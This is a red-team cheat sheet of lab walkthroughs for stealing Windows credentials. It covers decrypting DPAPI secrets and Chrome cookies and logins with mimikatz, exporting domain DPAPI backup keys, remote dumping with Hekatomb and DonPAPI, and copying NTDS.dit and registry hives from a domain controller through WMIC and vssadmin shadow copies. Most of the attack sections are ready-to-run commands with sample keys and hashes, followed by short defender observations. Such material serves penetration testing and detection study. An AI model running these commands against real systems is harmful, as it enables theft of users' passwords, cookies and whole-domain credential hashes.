# DPAPI Secrets, SAM Registry & Domain Controller VSS Extraction

**[← Back to Articles Catalog](../README.md)** · **[🦊 Fox Main Cheat Sheet](../../README.md)**

> [!NOTE]
> **Category:** `Red Team / Credential Access` · **Reading Time:** `~8 min`  
> **Topics:** `dpapi`, `masterkey`, `mimikatz`, `c++`, `sam`, `ntds.dit`, `vssadmin`, `shadow-copy`  
>
> Practical walkthroughs and C++ implementations for decrypting Windows DPAPI secrets, extracting local credentials, and dumping Domain Controller hashes via WMIC and Volume Shadow Copies.

---

## Overview

- [Windows - DPAPI](#windows---dpapi)
- [Summary](#summary)
- [Data Protection API](#data-protection-api)
  - [List Credential Files](#list-credential-files)
  - [DPAPI LocalMachine Context](#dpapi-localmachine-context)
  - [Mimikatz - Credential Manager & DPAPI](#mimikatz---credential-manager--dpapi)
  - [Hekatomb - Steal all credentials on domain](#hekatomb---steal-all-credentials-on-domain)
  - [DonPAPI - Dumping DPAPI credz remotely](#donpapi---dumping-dpapi-credz-remotely)
- [References](#references)
- [Lab: Reading DPAPI Encrypted Secrets with Mimikatz & C++](#lab-reading-dpapi-encrypted-secrets-with-mimikatz--c)
- [Overview](#overview-1)
- [Reading Chrome Cookies and Login Data](#reading-chrome-cookies-and-login-data)
- [Protecting and Unprotecting Data](#protecting-and-unprotecting-data)
- [Decrypting Other User's Secrets](#decrypting-other-users-secrets)
  - [Retrieving MasterKey with User's Password](#retrieving-masterkey-with-users-password)
- [Extracting DPAPI Backup Keys with Domain Admin](#extracting-dpapi-backup-keys-with-domain-admin)
- [Using DPAPIs to Encrypt / Decrypt Data in C++](#using-dpapis-to-encrypt--decrypt-data-in-c)
  - [CryptProtectData](#cryptprotectdata)
  - [CryptUnprotectData](#cryptunprotectdata)
  - [Decrypting Remote Desktop Connection Manager Passwords from .rdg](#decrypting-remote-desktop-connection-manager-passwords-from-rdg)
- [References](#references-1)
- [Lab: Dumping DC Hashes via WMIC & VSS Shadow Copy](#lab-dumping-dc-hashes-via-wmic--vss-shadow-copy)
- [Execution](#execution)
- [Observations](#observations)
- [References](#references-2)

---

## Windows - DPAPI

> On Windows, credentials saved in the Windows Credentials Manager are encrypted using Microsoft's Data Protection API and stored as "blob" files in user AppData folder.

## Summary

* `Data Protection API`
    * `List Credential Files`
    * `DPAPI LocalMachine Context`
    * `Mimikatz - Credential Manager & DPAPI`
    * `Hekatomb - Steal all credentials on domain`
    * `DonPAPI - Dumping DPAPI credz remotely`

## Data Protection API

* Outside of a domain: the user's `password hash` is used to encrypt these "blobs".
* Inside a domain: the `domain controller's master key` is used to encrypt these blobs.

With the extracted private key of the domain controller, it is possible to decrypt all the blobs, and therefore to recover all the secrets recorded in the Windows identification manager of all the work  
stations in the domain.

```ps1
vaultcmd /list

VaultCmd /listcreds:<namevault>|<guidvault> /all
vaultcmd /listcreds:"Windows Credentials" /all
```

### List Credential Files

```ps1
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\

Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

### DPAPI LocalMachine Context

The `LocalMachine` context is used to protect data that is intended to be shared across different users or services on a single machine. This means that any user or service running on the machine can access the protected data with the appropriate credentials.

In contrast, the `CurrentUser` context is used to protect data that is intended to be accessed only by the user who encrypted it, and cannot be accessed by other users or services on the same machine.

```ps1
$a = [System.Convert]::FromBase64String("AQAAANCMnd[...]")
$b = [System.Security.Cryptography.ProtectedData]::Unprotect($a, $null, [System.Security.Cryptography.DataProtectionScope]::LocalMachine)
[System.Text.Encoding]::ASCII.GetString($b)
```

### Mimikatz - Credential Manager & DPAPI

```powershell
# check the folder to find credentials
dir C:\Users\<username>\AppData\Local\Microsoft\Credentials\*

# check the file with mimikatz
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\2647629F5AA74CD934ECD2F88D64ECD0
# find master key
mimikatz !sekurlsa::dpapi
# use master key
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\2647629F5AA74CD934ECD2F88D64ECD0 /masterkey:95664450d90eb2ce9a8b1933f823b90510b61374180ed5063043273940f50e728fe7871169c87a0bba5e0c470d91d21016311727bce2eff9c97445d444b6a17b

# find and export backup keys
lsadump::backupkeys /system:dc01.lab.local /export
# use backup keys
dpapi::masterkey /in:"C:\Users\<USERNAME>\AppData\Roaming\Microsoft\Protect\S-1-5-21-2552734371-813931464-1050690807-1106\3e90dd9e-f901-40a1-b691-84d7f647b8fe" /pvk:ntds_capi_0_d2685b31-402d-493b-8d12-5fe48ee26f5a.pvk
```

### Hekatomb - Steal all credentials on domain

> [ProcessusT/Hekatomb](https://github.com/ProcessusT/HEKATOMB) is a python script that connects to LDAP directory to retrieve all computers and users informations. Then it will download all DPAPI blob of all users from all computers. Finally, it will extract domain controller private key through RPC uses it to decrypt all credentials.

```python
pip3 install hekatomb
hekatomb -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp
```

![Data in memory](https://github.com/ProcessusT/HEKATOMB/raw/main/.assets/github1.png)

### DonPAPI - Dumping DPAPI credz remotely

* [login-securite/DonPAPI](https://github.com/login-securite/DonPAPI)

```ps1
DonPAPI.py domain/user:passw0rd@target
DonPAPI.py --hashes <LM>:<NT> domain/user@target

# using domain backup key
dpapi.py backupkeys --export -t domain/user:passw0rd@target_dc_ip
python DonPAPI.py -pvk domain_backupkey.pvk domain/user:passw0rd@domain_network_list
```

## References

* [DPAPI - Extracting Passwords - HackTricks](https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords)
* [DON PAPI, OU L’ART D’ALLER PLUS LOIN QUE LE DOMAIN ADMIN - LoginSecurité - CORTO GUEGUEN - 4 MARS 2022](https://www.login-securite.com/2022/03/04/don-papi-ou-lart-daller-plus-loin-que-le-avec-dpapi/)

---

## Lab: Reading DPAPI Encrypted Secrets with Mimikatz & C++

This lab is based on the article posted by [harmj0y](https://twitter.com/harmj0y) [https://www.harmj0y.net/blog/redteaming/operational-guidance-for-offensive-user-dpapi-abuse/](https://www.harmj0y.net/blog/redteaming/operational-guidance-for-offensive-user-dpapi-abuse/). The aim is to get a bit more familiar with DPAPI, explore some of the mimikatz capabilities related to DPAPI and also play around with DPAPI in Windows development environment in C++.

Big shout out to [@harmj0y](https://twitter.com/harmj0y) for that I constantly find myself landing on his amazing blog posts and [@gentilkiwi](https://twitter.com/gentilkiwi) for giving this world mimikatz.

## Overview

* DPAPI stands for Data Protection API.
* DPAPI for the sake of this lab contains 2 functions - for encrypting (`CryptProtectData`) and decrypting (`CryptUnprotectData`) data.
* Created to help developers that know little about cryptography make their programs better at securing users' data.
* Encrypts secrets like wifi passwords, vpn, IE, Chrome, RDP, etc.
* Transparent to end users - programs (i.e Chrome use the two APIs) with user's master key which is based on the user's actual logon password.

## Reading Chrome Cookies and Login Data

If you have compromised as system and run under a particular user's context, you can decrypt their DPAPI secrets without knowing their logon password easily with mimikatz.

In this case - let's check user's Google Chrome cookies for a currently logged on user:

**File: `attacker@victim`**
```csharp
dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Cookies"
```


![](../.assets/labs/Screenshot_from_2019-04-13_15-31-49.png)

Or Chrome's saved credentials:

**File: `attacker@victim`**
```csharp
dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data" /unprotect
```


![](../.assets/labs/Screenshot_from_2019-04-13_15-34-29.png)

## Protecting and Unprotecting Data

Using mimikatz, we can easily encrypt any data that will only be accessible to currently logged on user (unless a bad admin comes by - more on this later):

```csharp
dpapi::protect /data:"spotless"
```




```csharp
dpapi::blob /in:"c:\users\mantvydas\desktop\spotless.bin" /unprotect
```

![](../.assets/labs/Screenshot_from_2019-04-13_15-43-02.webp)

## Decrypting Other User's Secrets

If you compromised a system and you see that there are other users on the system, you can attempt reading their secrets, but you will not be able to do so since you do not have their DPAPI master key, yet.


**File: `attacker@victim`**
```csharp
dpapi::chrome /in:"c:\users\spotless.offense\appdata\local\Google\Chrome\User Data\Default\Login Data" /unprotect
```


As mentioned, we see an error message suggesting `CryptUnprotectData` is having some issues decrypting the requested secrets:

![](../.assets/labs/Screenshot_from_2019-04-13_15-55-38.png)

If you escalated privilges, you can try looking for the master key in memory:

**File: `attacker@victim`**
```
sekurlsa::dpapi
```



![](../.assets/labs/Screenshot_from_2019-04-13_16-03-34.png)


**File: `attacker@victim`**
```csharp
dpapi::chrome /in:"c:\users\spotless.offense\appdata\local\Google\Chrome\User Data\Default\Login Data" /unprotect /masterkey:b5e313e344527c0ec4e016f419fe7457f2deaad500f68baf48b19eb0b8bc265a0669d6db2bddec7a557ee1d92bcb2f43fbf05c7aa87c7902453d5293d99ad5d6
```


![](../.assets/labs/Screenshot_from_2019-04-13_16-05-55.png)

Additionally, note that if the user is not logged on, but you have their password, just spawn a process with their creds and repeat the above steps to retrieve their secrets.

### Retrieving MasterKey with User's Password

Same could be achieved if user's SID, their logon password and master key's GUIDs are known:

**File: `attacker@victim`**
```csharp
dpapi::masterkey /in:"C:\Users\spotless.OFFENSE\AppData\Roaming\Microsoft\Protect\S-1-5-21-2552734371-813931464-1050690807-1106\3e90dd9e-f901-40a1-b691-84d7f647b8fe" /sid:S-1-5-21-2552734371-813931464-1050690807-1106 /password:123456 /protected
```


![](../.assets/labs/Screenshot_from_2019-04-13_18-02-42.webp)

## Extracting DPAPI Backup Keys with Domain Admin

It's possible to extract DPAPI backup keys from the Domain Controller that will enable us to decrypt any user's master key which in turn will allow us to decrypt users' secrets.

While running as a `Domain Admin`, let's dump the DPAPI backup keys:

**File: `attacker@victim`**
```csharp
lsadump::backupkeys /system:dc01.offense.local /export
```


![](../.assets/labs/Screenshot_from_2019-04-13_16-57-55.png)


**File: `attacker@victim`**
```csharp
dpapi::masterkey /in:"C:\Users\spotless.OFFENSE\AppData\Roaming\Microsoft\Protect\S-1-5-21-2552734371-813931464-1050690807-1106\3e90dd9e-f901-40a1-b691-84d7f647b8fe" /pvk:ntds_capi_0_d2685b31-402d-493b-8d12-5fe48ee26f5a.pvk
```


![](../.assets/labs/Screenshot_from_2019-04-13_17-11-48.png)


**File: `attacker@victim`**
```csharp
dpapi::chrome /in:"c:\users\spotless.offense\appdata\local\Google\Chrome\User Data\Default\Login Data" /masterkey:b5e313e344527c0ec4e016f419fe7457f2deaad500f68baf48b19eb0b8bc265a0669d6db2bddec7a557ee1d92bcb2f43fbf05c7aa87c7902453d5293d99ad5d6
```


![](../.assets/labs/Screenshot_from_2019-04-13_17-16-47.png)

## Using DPAPIs to Encrypt / Decrypt Data in C++

### CryptProtectData


```cpp
#include "pch.h"
#include <iostream>
#include <Windows.h>
#include <dpapi.h>

int main()
{
	DATA_BLOB plainBlob = { 0 };
	DATA_BLOB encryptedBlob = { 0 };
	BYTE dataBytes[] = "spotless";
	HANDLE outFile = CreateFile(L"c:\\users\\mantvydas\\desktop\\encrypted.bin", GENERIC_ALL, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	
	plainBlob.pbData = dataBytes;
	plainBlob.cbData = sizeof(dataBytes);
	
	CryptProtectData(&plainBlob, NULL, NULL, NULL, NULL, CRYPTPROTECT_LOCAL_MACHINE, &encryptedBlob);
	WriteFile(outFile, encryptedBlob.pbData, encryptedBlob.cbData, NULL, NULL);

	return 0;
}
```


![](../.assets/labs/Screenshot_from_2019-04-13_20-30-47.png)

We can now try to decrypt our binary blob file using mimikatz as we did earlier with:

```csharp
dpapi::blob /in:"c:\users\mantvydas\desktop\encrypted.bin" /unprotect
```



![](../.assets/labs/Screenshot_from_2019-04-13_20-31-58.webp)

We can see the decryption produced the following output:

**File: `decryptedBlob`**
```csharp
73 70 6f 74 6c 65 73 73 00
```



### CryptUnprotectData


We will use the updated code :

```cpp
#include "pch.h"
#include <iostream>
#include <Windows.h>
#include <dpapi.h>

int main()
{
	DATA_BLOB plainBlob = { 0 };
	DATA_BLOB encryptedBlob = { 0 };
	BYTE dataBytes[] = "spotless";
	BYTE inBytes[300] = {0};
	BYTE outBytes[300] = {0};
	HANDLE outFile = CreateFile(L"c:\\users\\mantvydas\\desktop\\encrypted.bin", GENERIC_ALL, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	HANDLE inFile = CreateFile(L"c:\\users\\mantvydas\\desktop\\spotless.bin", GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	DWORD fileSize = 0; 

	//encrypt
	plainBlob.pbData = dataBytes;
	plainBlob.cbData = sizeof(dataBytes);
	CryptProtectData(&plainBlob, NULL, NULL, NULL, NULL, CRYPTPROTECT_LOCAL_MACHINE, &encryptedBlob);
	WriteFile(outFile, encryptedBlob.pbData, encryptedBlob.cbData, NULL, NULL);
	
	//decrypt
	fileSize = GetFileSize(inFile, NULL);
	ReadFile(inFile, encryptedBlob.pbData, fileSize , NULL, NULL);
	encryptedBlob.cbData = fileSize;
	CryptUnprotectData(&encryptedBlob, NULL, NULL, NULL, NULL, 0, &plainBlob);

	return 0;
}
```

We can see that the decryption was successful:

![](../.assets/labs/Screenshot_from_2019-04-13_21-21-26.webp)

### Decrypting Remote Desktop Connection Manager Passwords from .rdg

It's possible to decrypt passwords from an .rdg file that is used by Remote Desktop Connection Manager and below shows the process.


![](../.assets/labs/Screenshot_from_2019-04-17_19-45-00.png)


![](../.assets/labs/Screenshot_from_2019-04-17_19-45-47.png)

Let's decode the base64:

```csharp
echo AQAAANCMnd8BFdERjHoAwE/Cl+sBAAAA0odLHavOPUOnyENNv8ru+gAAAAACAAAAAAAQZgAAAAEAACAAAACVZ0Qg0gf+sYztEiGlD1BfhlJkEmdgMhBdOLXDGNkPvAAAAAAOgAAAAAIAACAAAADiIyAzYqd2zcv5OBNhfxv0v2BwxM4gsJpWfvmmTMxdGRAAAAC8dwNLyhgFHZwGdEVZ5aRIQAAAAPUIoCdUz0vCV7WtgBeEwBumpcqXJ++CJOxBRQGtRLpY7TjDL5tIvdWqVR62oqXNsG4QwCRrusnhECgxzjE4HEU= | base64 -d | hexdump -C
```


![](../.assets/labs/Screenshot_from_2019-04-17_19-52-36.webp)


![](../.assets/labs/Screenshot_from_2019-04-17_19-58-54.png)


![](../.assets/labs/Screenshot_from_2019-04-17_20-05-04.webp)

Same technique could be used to decrypt Chrome's cookies/logins, wifi passwords and whatever else Windows stores encrypted with DPAPI.

Note that this exercise using C++ was possible because DPAPI uses currently logged on user's credentials to encrypt/decrypt the data. If we wanted to decrypt a blob encrypted by another user, we would need to revert to the previous tactics (using mimikatz) since this C++ code does not deal with other users' master keys.

A good way to enumerate DPAPI goodies on a compromised system is to use harmj0y's [SeatBelt](https://github.com/GhostPack/Seatbelt/commit/5b3e69c16cc1668622a0e666162b35cb9f7243ca).

## References

<https://www.harmj0y.net/blog/redteaming/operational-guidance-for-offensive-user-dpapi-abuse/>

<https://www.dsinternals.com/en/retrieving-dpapi-backup-keys-from-active-directory/>

<https://www.harmj0y.net/blog/redteaming/offensive-encrypted-data-storage-dpapi-edition/>

<https://www.synacktiv.com/ressources/univershell_2017_dpapi.pdf>

---

## Lab: Dumping DC Hashes via WMIC & VSS Shadow Copy

This quick labs hows how to dump all user hashes from the DC by creating a shadow copy of the C drive using vssadmin - remotely.

This lab assumes the attacker has already gained administratrative access to the domain controller.

## Execution

Create a shadow copy of the C drive of the Domain Controller:

**File: `attacker@victim`**
```csharp
wmic /node:dc01 /user:administrator@offense /password:123456 process call create "cmd /c vssadmin create shadow /for=C: 2>&1"
```


![](../.assets/labs/Annotation_2019-05-23_213609.png)

Copy the NTDS.dit, SYSTEM and SECURITY hives to C:\temp on the DC01:

**File: `attacker@victim`**
```csharp
wmic /node:dc01 /user:administrator@offense /password:123456 process call create "cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit c:\temp\ & copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM c:\temp\ & copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SECURITY c:\temp\"
```


Below shows the above command executed on the attacking machine (right) and the files being dumped to c:\temp on the DC01 on the left:

![](../.assets/labs/dc-dump_1_.gif)

Mount the DC01\c$\temp locally in order to retrieve the dumped files:

**File: `attacker@victim`**
```csharp
net use j: \\dc01\c$\temp /user:administrator 123456; dir j:\
```


![](../.assets/labs/Annotation_2019-05-23_222654.png)

Now, of you go extracting hashes with secretsdump as shown here:

ntds.dit-enumeration.md

## Observations

A quick note for defenders on the proces ancestry:

![](../.assets/labs/Annotation_2019-05-23_213352.png)

and of course commandlines:

![](../.assets/labs/Annotation_2019-05-23_223432.png)

as well as service states:

![](../.assets/labs/Annotation_2019-05-23_223157.png)

...and of course the lateral movement piece:

![](../.assets/labs/Annotation_2019-05-23_230027.png)

## References

[https://twitter.com/netmux/status/1123936748000690178?s=12](https://twitter.com/netmux/status/1123936748000690178?s=12)

---

**[`^        back to top        ^`](#overview)** · **[← Back to Articles Catalog](../README.md)**
